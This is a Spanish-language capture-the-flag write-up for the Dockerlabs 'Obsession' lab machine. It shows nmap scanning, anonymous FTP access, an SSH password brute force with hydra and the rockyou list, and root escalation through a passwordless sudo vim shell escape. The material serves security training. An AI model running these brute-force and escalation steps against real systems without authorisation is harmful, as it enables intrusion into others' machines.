
**IP objetivo:** `172.17.0.2`

## 1. Reconocimiento (Nmap)

Se realiza un escaneo rápido de puertos con el fin de identificar los servicios expuestos por el objetivo:

**Comando:**

```bash
sudo nmap -T5 -sS -p- 172.17.0.2
```

Puertos encontrados:

- **21/tcp** — ftp
- **22/tcp** — ssh
- **80/tcp** — http

## 2. Enumeración web

El servicio HTTP muestra una página inicial que enlaza a una segunda página. No se encuentra nada relevante a simple vista, salvo un detalle interesante: se repite el mismo nombre de usuario en todo el sitio.

![Primera_pagina](Dockerlabs/Writeups/Very%20easy/Obsession/Imagenes/Primera_pagina.png)

![Segunda_pagina](Dockerlabs/Writeups/Very%20easy/Obsession/Imagenes/Segunda_pagina.png)

## 3. FTP anónimo

Se identifica que el servicio FTP permite el inicio de sesión anónimo:

**Comando y salida:**

```
ftp 172.17.0.2
Name: anonymous
Password: (vacío)
230 Login successful.
```

Listado de archivos disponibles:

```
-rw-r--r--    1 0        0             667 Jun 18  2024 chat-gonza.txt
-rw-r--r--    1 0        0             315 Jun 18  2024 pendientes.txt
```

Ambos archivos se descargan mediante el comando `get`.

### Contenido de `pendientes.txt`

```
1. Comprar el Voucher de la certificación eJPTv2 cuanto antes!
2. Aumentar el precio de mis asesorías online en la Web!
3. Terminar mi laboratorio vulnerable para la plataforma Dockerlabs!
4. Cambiar algunas configuraciones de mi equipo, creo que tengo ciertos
   permisos habilitados que no son del todo seguros...
```

### Contenido de `chat-gonza.txt`

```
[16:21, 16/6/2024] Gonza: pero en serio es tan guapa esa tal Nágore como dices?
[16:28, 16/6/2024] Russoski: es una auténtica princesa pff, le he hecho hasta un vídeo y todo, lo tengo ya subido y tengo la URL guardada
[16:29, 16/6/2024] Russoski: en mi ordenador en una ruta segura, ahora cuando quedemos te lo muestro si quieres
[21:52, 16/6/2024] Gonza: buah la verdad tenías razón eh, es hermosa esa chica, del 9 no baja
[21:53, 16/6/2024] Gonza: por cierto buen entreno el de hoy en el gym, noto los brazos bastante hinchados, así sí
[22:36, 16/6/2024] Russoski: te lo dije, ya sabes que yo tengo buenos gustos para estas cosas xD, y sí buen training hoy
```

No se encuentra nada explotable directamente en estos archivos, pero se confirma la existencia del usuario **russoski**, así como una pista temática relacionada con el "video" mencionado en la conversación.

## 4. Fuerza bruta SSH (Hydra + SecLists)

Con el usuario `russoski` confirmado, se ataca el servicio SSH:

**Comando:**

```bash
hydra -l russoski -P /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt ssh://172.17.0.2
```

> Ruta de `rockyou.txt` si se instala vía `yay`: `/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt`

**Credenciales encontradas:**

```
login: russoski
password: iloveme
```

## 5. Acceso SSH

**Comando:**

```bash
ssh russoski@172.17.0.2
```

El acceso es concedido. No se encuentra nada relevante navegando el home del usuario, por lo que se procede a revisar los privilegios sudo asignados.

## 6. Escalada de privilegios

**Comando:**

```bash
sudo -l
```

**Salida:**

```
User russoski may run the following commands on 33f2695f9de6:
    (root) NOPASSWD: /usr/bin/vim
```

Se observa que `vim` puede ejecutarse como root sin contraseña, un vector de escalada clásico documentado en GTFOBins.

Se ejecuta `sudo vim` y, desde el editor, se abre una shell mediante el siguiente comando interno:

```
:shell
```

Esto otorga acceso a una shell como **root**.

## 7. Hallazgo final

Ya con privilegios de root, se revisa el home de `russoski`:

**Comando y salida:**

```
ls
Video-Nagore-Fernandez.txt
```

El archivo resulta consistente con la pista dejada en el chat de FTP: la "ruta segura" donde Russoski guardaba el video.

## Recursos

- GTFOBins — vim: https://gtfobins.org/gtfobins/view/#shell